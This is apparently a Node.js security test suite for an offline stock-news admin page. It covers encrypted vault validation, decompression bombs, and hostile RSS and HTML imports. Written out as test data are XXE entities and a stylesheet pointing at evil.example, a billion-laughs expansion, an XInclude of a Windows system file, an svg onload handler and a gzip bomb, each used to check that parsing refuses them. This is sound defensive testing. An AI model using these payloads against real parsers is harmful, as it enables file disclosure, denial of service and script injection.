// Security tests of the offline News Admin page (phase 2 hardening): malformed and hostile vaults, decompression bombs, the PBKDF2
// policy, field lengths, tampering, wrong passwords, malicious NSE/BSE XML and HTML imports (XSS payloads), and parser time limits.
// Run: node tests/test_news_admin_web_security.js
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("fs"), path = require("path"), zlib = require("zlib");

const ROOT = path.join(__dirname, "..");
const NA = require(path.join(ROOT, "news_admin_web", "src", "core.js"));
const V = NA.vault;
const DIRECTORY = JSON.parse(fs.readFileSync(path.join(ROOT, "tests", "fixtures", "news_admin", "stock_directory_sample.json"), "utf8"));
const PW = "correct horse battery 42";
const NOW = new Date("2026-12-12T13:00:00+05:30");
const enc = (s) => new TextEncoder().encode(s);
let KEY, GOOD, DOC;

test.before(async () => {
  KEY = await V.createKey(PW);
  const st = NA.state.empty(); st.directory = DIRECTORY;
  GOOD = await V.seal(KEY, st, NOW);
  DOC = JSON.parse(GOOD);
});
const clone = () => JSON.parse(JSON.stringify(DOC));
const b64of = (n) => V._b64(new Uint8Array(n));
async function refusedFast(text, re, maxMs) {
  const t = Date.now();
  await assert.rejects(V.open(typeof text === "string" ? text : JSON.stringify(text), PW), re);
  const ms = Date.now() - t;
  if (maxMs) assert.ok(ms < maxMs, "refused in " + ms + " ms: the check must come before any key derivation");
}

// ------------------------------------------------------------------------------------------------ PBKDF2 policy (before any cryptography)
test("KDF policy: fewer than 600,000 PBKDF2 rounds, non-integers, strings, huge counts, other hashes or KDFs are refused before key derivation", async () => {
  for (const it of [1, 1000, 100000, 599999, 600000.5, "600000", null, -600000, 2000001, 1e9, Infinity]) {
    const d = clone(); d.kdf.iterations = it;
    await refusedFast(d, /unsupported key settings|unsupported or damaged/, 120);
  }
  for (const [k, v] of [["hash", "SHA-1"], ["hash", "SHA-512"], ["name", "scrypt"], ["name", "pbkdf2"]]) {
    const d = clone(); d.kdf[k] = v;
    await refusedFast(d, /unsupported key settings/, 120);
  }
});

test("KDF policy: the allowed range opens only when the AAD-bound value is genuine (600,001 is refused as tampered)", async () => {
  assert.equal(V.MIN_ITERATIONS, 600000);
  assert.equal(V.ITERATIONS, 600000);
  const d = clone(); d.kdf.iterations = 600001;
  await assert.rejects(V.open(JSON.stringify(d), PW), /wrong password or damaged/);
  assert.equal((await V.open(GOOD, PW)).state.items.length, 0);
});

// ------------------------------------------------------------------------------------------------ structure and lengths
test("malformed vaults: wrong format/version, missing or extra fields, wrong types, bad dates are refused before key derivation", async () => {
  const cases = [];
  const m = (f) => { const d = clone(); f(d); cases.push(d); };
  m((d) => { d.format = "stocklens-news-admin"; });            // the Python app's format
  m((d) => { d.version = 2; });
  m((d) => { delete d.created_at; });
  m((d) => { d.extra = 1; });
  m((d) => { delete d.kdf.salt; });
  m((d) => { d.kdf.extra = "x"; });
  m((d) => { d.key.extra = "x"; });
  m((d) => { d.data.extra = "x"; });
  m((d) => { d.key = []; });
  m((d) => { d.data = "x"; });
  m((d) => { d.created_at = "yesterday"; });
  m((d) => { d.created_at = 5; });
  for (const d of cases) await refusedFast(d, /cannot open/, 120);
  for (const t of ["", "null", "[]", "{}", "not json", "{\"format\":\"stocklens-news-admin-web\"}", "x".repeat(V.MAX_BYTES + 1)]) await refusedFast(t, /cannot open/, 400);
});

test("field lengths: salt 16, IVs 12, wrapped key 48 bytes, ciphertext within bounds; checked before key derivation", async () => {
  const bad = [["kdf", "salt", 15], ["kdf", "salt", 17], ["kdf", "salt", 0], ["key", "iv", 11], ["key", "iv", 16], ["data", "iv", 11], ["data", "iv", 13],
    ["key", "wrapped", 47], ["key", "wrapped", 49], ["key", "wrapped", 32], ["data", "ciphertext", 33], ["data", "ciphertext", 0]];
  for (const [sec, field, n] of bad) {
    const d = clone(); d[sec][field] = b64of(n);
    await refusedFast(d, /wrong field length|damaged/, 120);
  }
  assert.equal(V.SALT_BYTES, 16); assert.equal(V.IV_BYTES, 12); assert.equal(V.WRAPPED_BYTES, 48);
});

test("strict base64: whitespace, URL-safe characters, missing padding and junk are refused", async () => {
  for (const v of [" " + DOC.kdf.salt, DOC.kdf.salt.replace(/=+$/, ""), DOC.kdf.salt.replace(/\+/g, "-").replace(/\//g, "_") + "-", "@@@@", 123, null]) {
    const d = clone(); d.kdf.salt = v;
    await refusedFast(d, /cannot open/, 120);
  }
});

// ------------------------------------------------------------------------------------------------ tampering and wrong passwords
test("tampering: one flipped bit in any field, or any header change, is refused; the error never says which", async () => {
  const flip = (s, at) => { const u = V._unb64(s); u[at % u.length] ^= 1; return V._b64(u); };
  const cases = [];
  for (const [sec, field] of [["kdf", "salt"], ["key", "iv"], ["key", "wrapped"], ["data", "iv"], ["data", "ciphertext"]]) {
    for (const at of [0, 7, 1000]) { const d = clone(); d[sec][field] = flip(d[sec][field], at); cases.push(d); }
  }
  { const d = clone(); d.created_at = "2020-01-01T00:00:00+05:30"; cases.push(d); }
  for (const d of cases) await assert.rejects(V.open(JSON.stringify(d), PW), /^Error: cannot open: wrong password or damaged file$/);
});

test("wrong passwords: empty, near-miss, other case, over-long, non-string", async () => {
  for (const pw of ["", "correct horse battery 4", "Correct horse battery 42", "correct horse battery 42 ", "x".repeat(V.MAX_PASSWORD + 1), null, 42]) {
    await assert.rejects(V.open(GOOD, pw), /wrong password or damaged/);
  }
});

// ------------------------------------------------------------------------------------------------ decompression limits
test("decompression bomb: a 100 MB payload compressed to ~100 KB is refused without inflating it all", async () => {
  const bomb = zlib.gzipSync(Buffer.alloc(100 * 1024 * 1024, 0x20), { level: 9 });
  assert.ok(bomb.length < 200 * 1024, "the bomb is small: " + bomb.length);
  const text = await V._sealCompressed(KEY, new Uint8Array(bomb), NOW);
  const before = process.memoryUsage().arrayBuffers;
  await assert.rejects(V.open(text, PW), /larger than 64 MB/);
  const grew = process.memoryUsage().arrayBuffers - before;
  assert.ok(grew < 96 * 1024 * 1024, "buffers grew by " + Math.round(grew / 1048576) + " MB");
});

test("decompression limit is applied while streaming (direct check with a small limit)", async () => {
  const gz = new Uint8Array(zlib.gzipSync(Buffer.alloc(5 * 1024 * 1024, 0x41)));
  await assert.rejects(V._gunzipLimited(gz, 1024 * 1024), /larger than 1 MB/);
  const ok = await V._gunzipLimited(new Uint8Array(zlib.gzipSync(Buffer.from("hello"))), 1024);
  assert.equal(new TextDecoder().decode(ok), "hello");
});

test("payloads that are not gzip, truncated gzip, gzip with trailing junk, invalid UTF-8 or JSON, or not a News Admin state are refused", async () => {
  const good = zlib.gzipSync(Buffer.from(JSON.stringify(NA.state.empty())));
  const payloads = [
    [new Uint8Array(64).fill(7), /damaged/],                                                     // random, no gzip header
    [new Uint8Array(good.subarray(0, good.length - 6)), /damaged/],                              // truncated
    [new Uint8Array(Buffer.concat([good, Buffer.from("junk-after-the-end")])), /damaged/],       // trailing junk
    [new Uint8Array(zlib.gzipSync(Buffer.from([0xff, 0xfe, 0xfd]))), /damaged/],                 // not UTF-8
    [new Uint8Array(zlib.gzipSync(Buffer.from("{not json"))), /damaged/],
    [new Uint8Array(zlib.gzipSync(Buffer.from("[]"))), /not a News Admin database/],
    [new Uint8Array(zlib.gzipSync(Buffer.from(JSON.stringify({ schema_version: 1, items: [{ id: "x" }], events: [], directory: null })))), /malformed item/],
  ];
  for (const [p, re] of payloads) await assert.rejects(V.open(await V._sealCompressed(KEY, p, NOW), PW), re);
});

test("saving refuses a state that could not be opened again (over the size limit)", async () => {
  const big = NA.state.empty();
  big.events = [{ at: "2026-12-12T00:00:00+05:30", item_id: null, action: "x", detail: "y".repeat(V.MAX_PLAIN) }];
  await assert.rejects(V.seal(KEY, big, NOW), /would be larger than 64 MB/);
});

// ------------------------------------------------------------------------------------------------ password change and recovery
test("password change: new file opens only with the new password; older files still open with the old one (recovery)", async () => {
  const st = NA.state.empty(); st.directory = DIRECTORY;
  const before = await V.seal(KEY, st, NOW);
  const k2 = await V.rewrap(PW, KEY, "a different long passphrase 9", before);
  st.events.push({ at: "2026-12-12T13:00:00+05:30", item_id: null, action: "marker", detail: "" });
  const after = await V.seal(k2, st, NOW);
  await assert.rejects(V.open(after, PW), /wrong password/);
  assert.equal((await V.open(after, "a different long passphrase 9")).state.events.length, 1);
  assert.equal((await V.open(before, PW)).state.events.length, 0);
  await assert.rejects(V.rewrap("not the password 1", KEY, "a different long passphrase 9", before), /wrong password/);
  await assert.rejects(V.rewrap(PW, KEY, "short", before), /at least 12/);
  const locked = await V.lockInMemory(k2, st);                         // the idle lock uses the same format and key
  assert.equal((await V.open(locked, "a different long passphrase 9")).state.events.length, 1);
});

// ------------------------------------------------------------------------------------------------ malicious imports
const { XSS, BAD_LINKS, xssRss, xssHtml } = require("./news_admin_web_hostile.js");

async function assertInert(parsed) {
  const st = NA.state.empty(); st.directory = DIRECTORY;
  const res = await NA.state.addDrafts(st, parsed.records, NOW);
  assert.ok(res.added.length > 0);
  for (const it of res.added) {
    assert.equal(it.source_url, "", "unsafe links are always dropped: " + it.source_url);
    for (const f of ["headline", "source_headline", "company"]) {
      const v = f === "company" ? (it.company ? it.company.name : "") : it[f];
      if (NA.text.hasHtml(v)) assert.ok(it.problems.some((p) => p.startsWith("headline_has_html") || p.startsWith("link_missing")), "markup-like text blocks approval");
    }
    assert.equal(it.state, "pending");
    assert.notEqual(it.rights.status, "clear");
    assert.ok(!NA.items.canApprove(it, true).ok, "a hostile record can never be approved as imported");
  }
  return res.added;
}

test("XSS payloads in an NSE RSS file (escaped and CDATA): text only, links dropped, nothing approvable", async () => {
  const r = NA.feeds.parse(enc(xssRss()), "NSE");
  assert.equal(r.records.length, XSS.length * 2);
  const blob = JSON.stringify(r.records);
  assert.ok(!/<[A-Za-z!\/?]/.test(blob), "no markup survives parsing (handler text may remain, but only as inert text)");
  await assertInert(r);
});

test("XSS payloads in a saved NSE HTML page: scripts and handlers dropped, cells read as text, links dropped", async () => {
  const r = NA.feeds.parse(enc(xssHtml()), "NSE");
  assert.equal(r.format, "html-table");
  assert.equal(r.records.length, XSS.length);
  const blob = JSON.stringify(r.records);
  assert.ok(!/<[A-Za-z!\/?]/.test(blob), blob.slice(0, 400));
  await assertInert(r);
});

test("XSS payloads in BSE blocks and BSE RSS", async () => {
  const blocks = XSS.map((p, i) => `<div>${p} Co - 50011${i % 10} - ${p} Receipt Of Order</div><div>${p}</div><div><a href="${BAD_LINKS[i % BAD_LINKS.length].replace(/"/g, "&quot;")}">pdf</a></div><div>Exchange Disseminated Time 11-12-2026 13:${String(i).padStart(2, "0")}:00</div>`).join("");
  const r1 = NA.feeds.parse(enc(`<html><body><p>BSE Ltd</p>${blocks}</body></html>`), "BSE");
  assert.ok(r1.records.length >= 1);
  assert.ok(!/<[A-Za-z!\/?]/.test(JSON.stringify(r1.records)));
  await assertInert(r1);
  const rss = `<?xml version="1.0"?><rss><channel><title>BSE - Latest Corporate Announcements</title><link>https://www.bseindia.com/</link>${XSS.map((p, i) =>
    `<item><title><![CDATA[${p} Ltd - 50011${i % 10} - ${p}]]></title><link><![CDATA[${BAD_LINKS[i % BAD_LINKS.length]}]]></link><pubDate>Thu, 11 Dec 2026 14:${String(i).padStart(2, "0")}:00 +0530</pubDate></item>`).join("")}</channel></rss>`;
  const r2 = NA.feeds.parse(enc(rss), "BSE");
  assert.ok(!/<[A-Za-z!\/?]/.test(JSON.stringify(r2.records)));
  await assertInert(r2);
});

test("an unclosed script or iframe hides the rest of a saved page (read as a browser would); the import then finds nothing", () => {
  for (const open of ["<script>", "<iframe src=x>", "<textarea>", "<style>"]) {
    const page = "<html><body><p>National Stock Exchange</p>" + open + "<table><tr><th>SYMBOL</th><th>SUBJECT</th><th>BROADCAST DATE/TIME</th></tr><tr><td>LT</td><td>Order</td><td>11-Dec-2026 10:00:00</td></tr></table></body></html>";
    assert.throws(() => NA.feeds.parse(enc(page), "NSE"), /no_records/, open);
  }
  const svg = "<html><body><p>National Stock Exchange</p><svg onload=alert(1)><table><tr><th>SYMBOL</th><th>SUBJECT</th><th>BROADCAST DATE/TIME</th></tr><tr><td>LT</td><td>Order</td><td>11-Dec-2026 10:00:00</td></tr></table></body></html>";
  assert.equal(NA.feeds.parse(enc(svg), "NSE").records.length, 1, "an unclosed svg only loses its own tag");
});

test("XML attacks: external entities, parameter entities, billion laughs, DOCTYPE after comments, xml-stylesheet, XInclude", () => {
  const cases = [
    `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "https://evil.example/x.dtd"> %p;]><rss><channel><item><title>x</title></item></channel></rss>`,
    `<?xml version="1.0"?><!-- c --><!DOCTYPE rss SYSTEM "https://evil.example/x.dtd"><rss><channel><item><title>x</title></item></channel></rss>`,
    `<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]><rss><channel><item><title>&b;</title></item></channel></rss>`,
    `<rss><channel><!DOCTYPE x [<!ENTITY y "z">]><item><title>&y;</title></item></channel></rss>`,
  ];
  for (const c of cases) assert.throws(() => NA.feeds.parse(enc(c), "NSE"), /unsafe_xml/);
  const ss = NA.feeds.parse(enc(`<?xml version="1.0"?><?xml-stylesheet href="https://evil.example/x.xsl"?><rss><channel><title>NSE News</title><item><title>A Co</title><description>Updates</description><pubDate>11-Dec-2026 10:00:00</pubDate></item></channel></rss>`), "NSE");
  assert.ok(ss.warnings.some((w) => w.includes("xml-stylesheet")));
  const xi = NA.feeds.parse(enc(`<rss xmlns:xi="http://www.w3.org/2001/XInclude"><channel><title>NSE News</title><item><title><xi:include href="file:///c:/windows/win.ini"/>A Co</title><pubDate>11-Dec-2026 10:00:00</pubDate></item></channel></rss>`), "NSE");
  assert.equal(xi.records[0].company, "A Co");
});

// ------------------------------------------------------------------------------------------------ parser time (ReDoS)
test("crafted 5 MB files are parsed or refused quickly (linear-time scanning)", () => {
  const N = NA.feeds.MAX_BYTES - 200;
  const cases = {
    "many unclosed <item": '<?xml version="1.0"?><rss><channel><title>NSE News</title>' + "<item ".repeat(N / 6 | 0),
    "many <title> in an item": '<?xml version="1.0"?><rss><channel><title>NSE News</title><item>' + "<title>x".repeat(N / 9 | 0),
    "many unclosed CDATA": '<?xml version="1.0"?><rss><channel><title>NSE News</title><item><description>' + "<![CDATA[".repeat(N / 9 | 0),
    "many <": "<html><body>National Stock Exchange<table>" + "<".repeat(N - 80),
    "many unclosed <script": "<html><body>National Stock Exchange<table>" + "<script ".repeat(N / 9 | 0),
    "many comments": "<html><body>National Stock Exchange<table>" + "<!--".repeat(N / 4 | 0),
    "many <table>": "<html><body>National Stock Exchange" + "<table>".repeat(N / 7 | 0),
    "many unclosed <tr><td": "<html><body>National Stock Exchange<table><tr><th>SYMBOL</th><th>SUBJECT</th></tr>" + "<tr><td>".repeat(N / 8 | 0),
    "one 5 MB line of ' - '": "<html><body>BSE Ltd " + "a - ".repeat(N / 4 | 0),
    "many unclosed <a href": "<html><body>BSE Ltd " + '<a href="x'.repeat(N / 10 | 0),
    "many entities": '<?xml version="1.0"?><rss><channel><title>NSE News</title><item><title>' + "&#x41;".repeat(N / 6 | 0) + "</title></item></channel></rss>",
  };
  for (const [name, text] of Object.entries(cases)) {
    const t = Date.now();
    try { NA.feeds.parse(enc(text), /BSE/.test(text.slice(0, 40)) ? "BSE" : "NSE"); } catch (e) { /* refusing is fine */ }
    const ms = Date.now() - t;
    assert.ok(ms < 3000, name + " took " + ms + " ms");
  }
});
